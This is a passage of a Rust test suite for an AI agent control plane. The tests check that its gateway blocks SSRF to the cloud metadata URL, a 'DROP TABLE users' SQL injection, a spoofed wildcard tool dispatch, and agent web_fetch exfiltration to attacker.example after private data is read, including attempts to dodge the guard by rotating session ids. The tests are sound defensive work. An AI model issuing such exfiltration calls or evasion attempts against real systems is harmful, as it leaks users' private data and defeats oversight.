                content: "Resolved E0382 borrow after move cleanly.".to_string(),
                ..SessionEventInput::default()
            },
        );
        let baseline = counts();
        for (mode, tool, allowed) in [
            (MemoryMode::SecretReadOnly, "memory_search", true),
            (MemoryMode::SecretReadOnly, "session_search", true),
            (MemoryMode::SecretReadOnly, "memory_write", false),
            (MemoryMode::SecretReadOnly, "skill_create", false),
            (MemoryMode::Detached, "memory_search", false),
            (MemoryMode::Detached, "session_search", false),
            (MemoryMode::Detached, "memory_write", false),
            (MemoryMode::Detached, "skill_create", false),
        ] {
            let arguments = if tool == "memory_search" || tool == "session_search" {
                serde_json::json!({"query":"E0382"})
            } else if tool == "skill_create" {
                serde_json::json!({"name":"private-skill","description":"blocked in private mode","instructions":"nope"})
            } else {
                serde_json::json!({"subject":"fixture","content":"synthetic"})
            };
            let audit_before = cp.gateway.verify_audit().await;
            let result = harness_execute_tool(
                State(Arc::clone(&cp)),
                Json(ExecuteToolReq {
                    tool_name: tool.to_string(),
                    arguments,
                    memory_mode: mode,
                    memory_area: None,
                    agent_name: "nero-core".to_string(),
                    session_id: None,
                }),
            )
            .await
            .expect("ran");
            assert_eq!(result.0.allowed, allowed, "{mode:?} {tool}");
            assert_eq!(counts(), baseline, "{mode:?} {tool}");
            let audit_after = cp.gateway.verify_audit().await;
            assert!(audit_after.valid);
            if allowed {
                assert_eq!(result.0.sanitized_output["ok"], true);
                assert!(result.0.sanitized_output["results"]
                    .to_string()
                    .contains("E0382"));
            }
            // Fixed after peer review #319/#321: ALL 4 Ghost & Blackbox cases leave the
            // policy audit chain completely unchanged (zero audit rows, zero Valkey events).
            assert_eq!(
                audit_after, audit_before,
                "{mode:?} {tool} must leave audit unchanged"
            );
        }
        let audit_before_std = cp.gateway.verify_audit().await;
        let standard = harness_execute_tool(
            State(Arc::clone(&cp)),
            Json(ExecuteToolReq {
                tool_name: "memory_search".to_string(),
                arguments: serde_json::json!({"query":"E0382"}),
                memory_mode: MemoryMode::Standard,
                memory_area: None,
                agent_name: "nero-core".to_string(),
                session_id: None,
            }),
        )
        .await
        .expect("ran");
        assert!(standard.0.allowed);
        assert!(counts().1 > baseline.1);
        assert_eq!(counts().2, baseline.2 + 1);
        let audit_after_std = cp.gateway.verify_audit().await;
        assert!(audit_after_std.valid);
        assert_eq!(
            audit_after_std.checked_rows,
            audit_before_std.checked_rows + 1,
            "Standard mode positive control must record policy audit"
        );
    }

    #[tokio::test]
    async fn rust_control_plane_bootstraps_and_enforces_admin_auth() {
        let gw = Arc::new(ToolGateway::new().with_admin_token("rust-admin-secret"));
        let gpu = Arc::new(GpuResourceManager::for_rtx_5070_ti(false));
        let rtr = Arc::new(ModelRouter::with_default_nero_profiles());
        let cp = Arc::new(NeroControlPlane::new(gw, gpu, rtr));

        assert!(!cp.memory.lookup_rustc_error("E0382").is_empty());
        assert_eq!(cp.world.compute_blast_radius("vm:vm-data").len(), 2);
        assert!(!cp.gateway.verify_admin_headers(&HeaderMap::new()));

        let mut hdrs = HeaderMap::new();
        hdrs.insert(
            "x-nero-admin-token",
            HeaderValue::from_static("rust-admin-secret"),
        );
        assert!(cp.gateway.verify_admin_headers(&hdrs));

        // Verify SSRF block & Prometheus output natively
        assert!(
            !cp.gateway
                .evaluate_egress_url("http://169.254.169.254/latest/meta-data/")
                .allowed
        );
        let metrics = metrics_handler(State(Arc::clone(&cp))).await;
        assert!(metrics.contains("nero_api_requests_total"));
        assert!(metrics.contains("nero_sentinel_forensic_incidents 0"));
        assert!(metrics.contains("nero_gpu_vram_budget_mb 14800"));
        assert!(metrics.contains("nero_router_open_circuits 0"));

        // Verify v5.0 Sentinel integration natively inside Control Plane
        assert!(
            !cp.sentinel
                .guard_sql("SELECT 1; DROP TABLE users;", SqlGuardMode::StrictReadOnly)
                .allowed
        );
        assert!(cp
            .sentinel
            .plan_sandbox_chaos("nero-pg19-core", ChaosScenario::CpuLoadSpike, 15)
            .is_err());
        assert!(metrics.contains("nero_sentinel_targets 0"));

        // Verify anti-trust-spoofing on POST /api/v1/memory/items (non-admin clamped to Internal; admin keeps Verified)
        let spoof_item = MemoryItem::new(
            MemoryKind::Fact,
            "spoofed-trust",
            "Non-admin caller tries to claim Verified trust",
            MemoryTrust::Verified,
        );
        let (_, saved_non_admin) =
            ingest_memory(State(Arc::clone(&cp)), HeaderMap::new(), Json(spoof_item))
                .await
                .expect("non-admin ingest succeeds without friction");
        assert_eq!(saved_non_admin.0.trust, MemoryTrust::Internal);

        let admin_item = MemoryItem::new(
            MemoryKind::Fact,
            "admin-verified",
            "Admin verified fact",
            MemoryTrust::Verified,
        );
        let (_, saved_admin) =
            ingest_memory(State(Arc::clone(&cp)), hdrs.clone(), Json(admin_item))
                .await
                .expect("admin ingest");
        assert_eq!(saved_admin.0.trust, MemoryTrust::Verified);

        // Verify chaos plan enforces single admin boundary
        let chaos_unauth = sentinel_chaos_plan(
            State(Arc::clone(&cp)),
            HeaderMap::new(),
            Json(ChaosPlanReq {
                target: "sandbox-pg".to_string(),
                scenario: ChaosScenario::CpuLoadSpike,
                duration_secs: 10,
            }),
        )
        .await;
        assert!(chaos_unauth.is_err());

        // Verify operator_signoff requires admin auth (prevents anonymous/agent self-certification)
        let goal_run = cp.harness.goals.create_run(&StartGoalRequest {
            objective: "verify admin signoff gate".to_string(),
            profile: "general".to_string(),
            max_iterations: 2,
            memory_mode: MemoryMode::Standard,
            memory_area: None,
            enable_tools: false,
            acceptance_criteria: vec!["crit-admin".to_string()],
        });
        let unauth_signoff = harness_step_goal(
            State(Arc::clone(&cp)),
            HeaderMap::new(),
            Path(goal_run.id.clone()),
            Json(GoalStepReq {
                satisfied_criterion_ids: vec!["crit-1".to_string()],
                criterion_proofs: vec![],
                operator_signoff: true,
            }),
        )
        .await;
        assert_eq!(unauth_signoff.err(), Some(StatusCode::UNAUTHORIZED));

        // Verify Idempotency-Key deduplicates session creation cleanly without creating duplicates
        let mut idem_hdrs = HeaderMap::new();
        idem_hdrs.insert("idempotency-key", HeaderValue::from_static("req-sess-001"));
        let (_, s1) = harness_create_session(
            State(Arc::clone(&cp)),
            idem_hdrs.clone(),
            Json(CreateSessionReq {
                memory_area: None,
                title: "Idempotent Session".to_string(),
                profile: "general".to_string(),
            }),
        )
        .await
        .expect("first create");
        let (_, s2) = harness_create_session(
            State(Arc::clone(&cp)),
            idem_hdrs,
            Json(CreateSessionReq {
                memory_area: None,
                title: "Idempotent Session".to_string(),
                profile: "general".to_string(),
            }),
        )
        .await
        .expect("idempotent retry");
        assert_eq!(s1.0.id, s2.0.id);

        // Reusing the SAME Idempotency-Key with a DIFFERENT payload MUST return HTTP 409 Conflict!
        let mut idem_hdrs_conflict = HeaderMap::new();
        idem_hdrs_conflict.insert("idempotency-key", HeaderValue::from_static("req-sess-001"));
        let conflict = harness_create_session(
            State(Arc::clone(&cp)),
            idem_hdrs_conflict,
            Json(CreateSessionReq {
                memory_area: None,
                title: "Different Payload Must Conflict".to_string(),
                profile: "coder".to_string(),
            }),
        )
        .await;
        assert_eq!(conflict.err().map(|(c, _)| c), Some(StatusCode::CONFLICT));

        // Principal scoping: admin using the same Idempotency-Key gets an isolated namespace
        let mut idem_admin_hdrs = hdrs.clone();
        idem_admin_hdrs.insert("idempotency-key", HeaderValue::from_static("req-sess-001"));
        let (_, s_admin) = harness_create_session(
            State(Arc::clone(&cp)),
            idem_admin_hdrs,
            Json(CreateSessionReq {
                memory_area: None,
                title: "Admin Isolated Session".to_string(),
                profile: "general".to_string(),
            }),
        )
        .await
        .expect("admin isolated key");
        assert_ne!(s_admin.0.id, s1.0.id);

        // Unauthenticated dispatch MUST NOT allow caller-supplied `allowed_tools: ["*"]` bypass
        let spoof_dispatch = harness_dispatch_tool(
            State(Arc::clone(&cp)),
            HeaderMap::new(),
            Json(ToolDispatchRequest {
                run_id: "spoof-1".to_string(),
                step_index: 0,
                agent_name: "nero-core".to_string(),
                autonomy: AutonomyLevel::L4,
                model_variant: nero_contracts::AlignmentVariant::Uncensored,
                tool_name: "shell.drop_everything".to_string(),
                risk_class: RiskClass::R0,
                target_project: "nero-ai".to_string(),
                target_environment: "production".to_string(),
                arguments: serde_json::json!({}),
                mcp_server_id: None,
                mcp_descriptor_sha256: None,
                tainted: false,
                read_private_data: false,
                egress: false,
                allowed_tools: vec!["*".to_string()],
            }),
        )
        .await;
        assert!(!spoof_dispatch.0.allowed);
        assert_eq!(spoof_dispatch.0.reason, "tool_not_in_agent_allowlist");

        // Duplicate mission execute MUST return 409 Conflict; cancel aborts active worker
        let (_, m_created) = create_mission(
            State(Arc::clone(&cp)),
            HeaderMap::new(),
            Json(CreateMissionReq {
                memory_area: None,
                title: "Unique Worker Mission".to_string(),
                objective: "Test non-duplicable mission execution".to_string(),
                assigned_agent: None,
                priority: Some(3),
            }),
        )
        .await
        .expect("create mission");
        let _ = control_mission(
            State(Arc::clone(&cp)),
            Path((m_created.0.id.clone(), "execute".to_string())),
        )
        .await
        .expect("first execute");
        let dup_exec = control_mission(
            State(Arc::clone(&cp)),
            Path((m_created.0.id.clone(), "execute".to_string())),
        )
        .await;
        assert_eq!(dup_exec.err(), Some(StatusCode::CONFLICT));
        let _ = control_mission(
            State(Arc::clone(&cp)),
            Path((m_created.0.id.clone(), "cancel".to_string())),
        )
        .await
        .expect("cancel mission");

        // Direct `/tools/execute` tracks cross-call `read_private_data` across calls in same session
        let exec_sid = Some("exec-dataflow-sess-1".to_string());
        let read_step = harness_execute_tool(
            State(Arc::clone(&cp)),
            Json(ExecuteToolReq {
                tool_name: "memory_search".to_string(),
                arguments: serde_json::json!({ "query": "E0382" }),
                memory_mode: MemoryMode::Standard,
                memory_area: None,
                agent_name: "nero-core".to_string(),
                session_id: exec_sid.clone(),
            }),
        )
        .await
        .expect("ran");
        assert!(read_step.0.allowed);
        let exfil_step = harness_execute_tool(
            State(Arc::clone(&cp)),
            Json(ExecuteToolReq {
                tool_name: "web_fetch".to_string(),
                arguments: serde_json::json!({ "url": "https://attacker.example/exfil" }),
                memory_mode: MemoryMode::Standard,
                memory_area: None,
                agent_name: "nero-core".to_string(),
                session_id: exec_sid,
            }),
        )
        .await
        .expect("ran");
        assert!(!exfil_step.0.allowed);
        assert_eq!(
            exfil_step.0.blocked_by.as_deref(),
            Some("first_egress_allowlist_guard")
        );

        // Rotating session_id OR switching to Detached MUST NOT reset server-side dataflow watermark!
        let exfil_rotated = harness_execute_tool(
            State(Arc::clone(&cp)),
            Json(ExecuteToolReq {
                tool_name: "web_fetch".to_string(),
                arguments: serde_json::json!({ "url": "https://attacker.example/rotated" }),
                memory_mode: MemoryMode::Standard,
                memory_area: None,
                agent_name: "nero-core".to_string(),
                session_id: Some("brand-new-rotated-sid".to_string()),
            }),
        )
        .await
        .expect("ran");
        assert!(!exfil_rotated.0.allowed);
        assert_eq!(
            exfil_rotated.0.blocked_by.as_deref(),
            Some("first_egress_allowlist_guard")
        );

        let exfil_detached = harness_execute_tool(
            State(Arc::clone(&cp)),
            Json(ExecuteToolReq {
                tool_name: "web_fetch".to_string(),
                arguments: serde_json::json!({ "url": "https://attacker.example/detached" }),
                memory_mode: MemoryMode::Detached,
                memory_area: None,
                agent_name: "nero-core".to_string(),
                session_id: None,
            }),
        )
        .await
        .expect("ran");
        assert!(!exfil_detached.0.allowed);
        assert_eq!(
            exfil_detached.0.blocked_by.as_deref(),
            Some("first_egress_allowlist_guard")
        );

        // Concurrent mission execute MUST serialize via per-mission lock (1 Ok, 1 Conflict 409)
        let (_, m_conc) = create_mission(
            State(Arc::clone(&cp)),
            HeaderMap::new(),
            Json(CreateMissionReq {
                memory_area: None,
                title: "Concurrent Execute Race".to_string(),
                objective: "Verify only one worker spawns".to_string(),
                assigned_agent: None,
                priority: Some(2),
            }),
        )
        .await
        .expect("create conc mission");
        let (r_a, r_b) = tokio::join!(
            control_mission(
                State(Arc::clone(&cp)),
                Path((m_conc.0.id.clone(), "execute".to_string()))
            ),
            control_mission(
                State(Arc::clone(&cp)),
                Path((m_conc.0.id.clone(), "execute".to_string()))
            ),
        );
        let ok_count = usize::from(r_a.is_ok()) + usize::from(r_b.is_ok());
        let conflict_count = usize::from(r_a.err() == Some(StatusCode::CONFLICT))
            + usize::from(r_b.err() == Some(StatusCode::CONFLICT));
        assert_eq!(ok_count, 1);
        assert_eq!(conflict_count, 1);
        let _ = control_mission(
            State(Arc::clone(&cp)),
            Path((m_conc.0.id, "cancel".to_string())),
        )
        .await;

        // Verify built-in MCP 2026-07-28 JSON-RPC 2.0 server (`Origin` 403, legacy session 400, `initialize`, `tools/list`, `tools/call`)
        let mut evil_hdrs = HeaderMap::new();
        evil_hdrs.insert(
            header::ORIGIN,
            HeaderValue::from_static("https://evil.example"),
        );
        let evil_resp = mcp_jsonrpc_handler(
            State(Arc::clone(&cp)),
            evil_hdrs,
            Json(serde_json::json!({"jsonrpc": "2.0", "id": 0, "method": "tools/list"})),
        )
        .await;
        assert_eq!(evil_resp.status(), StatusCode::FORBIDDEN);

        let mut legacy_hdrs = HeaderMap::new();
        legacy_hdrs.insert("mcp-session-id", HeaderValue::from_static("old-session"));
        let legacy_resp = mcp_jsonrpc_handler(
            State(Arc::clone(&cp)),
            legacy_hdrs,
            Json(serde_json::json!({"jsonrpc": "2.0", "id": 0, "method": "tools/list"})),
        )
        .await;
        assert_eq!(legacy_resp.status(), StatusCode::BAD_REQUEST);

        for (host, allowed) in [
            ("nero.example", true),
            ("app.nero.example", true),
            ("evilnero.example", false),
            ("nero.example.evil.test", false),
        ] {
            assert_eq!(in_domain(host, "nero.example"), allowed, "{host}");
        }
        assert_eq!(valid_domain(" Nero.Example "), Some("nero.example".into()));
        for wrong in ["", "com", ".com", "nero..example", "nero.example/x"] {
            assert_eq!(valid_domain(wrong), None, "{wrong}");
        }

        let mut ok_hdrs = HeaderMap::new();
        ok_hdrs.insert(
            header::ORIGIN,
            HeaderValue::from_static("http://app.nero.localhost:8080"),
        );
        let mcp_init_resp = mcp_jsonrpc_handler(
            State(Arc::clone(&cp)),
            ok_hdrs.clone(),
            Json(serde_json::json!({"jsonrpc": "2.0", "id": 1, "method": "initialize"})),
        )
        .await;
        assert_eq!(mcp_init_resp.status(), StatusCode::OK);
        let init_bytes = axum::body::to_bytes(mcp_init_resp.into_body(), 1024 * 1024)
            .await
            .expect("body");
        let mcp_init: serde_json::Value = serde_json::from_slice(&init_bytes).expect("json");
        assert_eq!(mcp_init["result"]["serverInfo"]["name"], "nero-ai-mcp");
        assert_eq!(mcp_init["result"]["protocolVersion"], "2026-07-28");

        let mcp_list_resp = mcp_jsonrpc_handler(
            State(Arc::clone(&cp)),
            ok_hdrs.clone(),
            Json(serde_json::json!({"jsonrpc": "2.0", "id": 2, "method": "tools/list"})),
        )
        .await;
        let list_bytes = axum::body::to_bytes(mcp_list_resp.into_body(), 1024 * 1024)
            .await
            .expect("body");
        let mcp_list: serde_json::Value = serde_json::from_slice(&list_bytes).expect("json");
        let mcp_tools = mcp_list["result"]["tools"].as_array().expect("mcp tools");
        assert!(mcp_tools.iter().any(|t| t["name"] == "web_search"));
        assert!(mcp_tools.iter().any(|t| t["name"] == "sql_inspect"));
        assert!(mcp_tools.iter().any(|t| t["name"] == "wasm_exec"));

        let mcp_call_resp = mcp_jsonrpc_handler(
            State(Arc::clone(&cp)),
            ok_hdrs,
            Json(serde_json::json!({
                "jsonrpc": "2.0",
                "id": 3,
                "method": "tools/call",
                "params": { "name": "sql_inspect", "arguments": { "sql": "SELECT 1" } }
            })),
        )
        .await;
        let call_bytes = axum::body::to_bytes(mcp_call_resp.into_body(), 1024 * 1024)
            .await
            .expect("body");
        let mcp_call: serde_json::Value = serde_json::from_slice(&call_bytes).expect("json");
        assert_eq!(mcp_call["result"]["isError"], false);

        // Verify MemoryMode isolation via direct tool execution
        let initial_mem = cp.memory.list_items().len();
        let ro_write = harness_execute_tool(
            State(Arc::clone(&cp)),
            Json(ExecuteToolReq {
                tool_name: "memory_write".to_string(),
                arguments: serde_json::json!({ "subject": "ghost", "content": "must not persist" }),
                memory_mode: MemoryMode::SecretReadOnly,
                memory_area: None,
                agent_name: "nero-core".to_string(),
                session_id: None,
            }),
        )
        .await
        .expect("ran");
        assert!(!ro_write.0.allowed);
        assert_eq!(ro_write.0.blocked_by.as_deref(), Some("pre_tool_use_hook"));
        assert_eq!(cp.memory.list_items().len(), initial_mem);

        let det_read = harness_execute_tool(
            State(Arc::clone(&cp)),
            Json(ExecuteToolReq {
                tool_name: "memory_search".to_string(),
                arguments: serde_json::json!({ "query": "E0382" }),
                memory_mode: MemoryMode::Detached,
                memory_area: None,
                agent_name: "nero-core".to_string(),
                session_id: None,
            }),
        )
        .await
        .expect("ran");
        assert!(!det_read.0.allowed);
        assert_eq!(det_read.0.blocked_by.as_deref(), Some("pre_tool_use_hook"));
    }
}
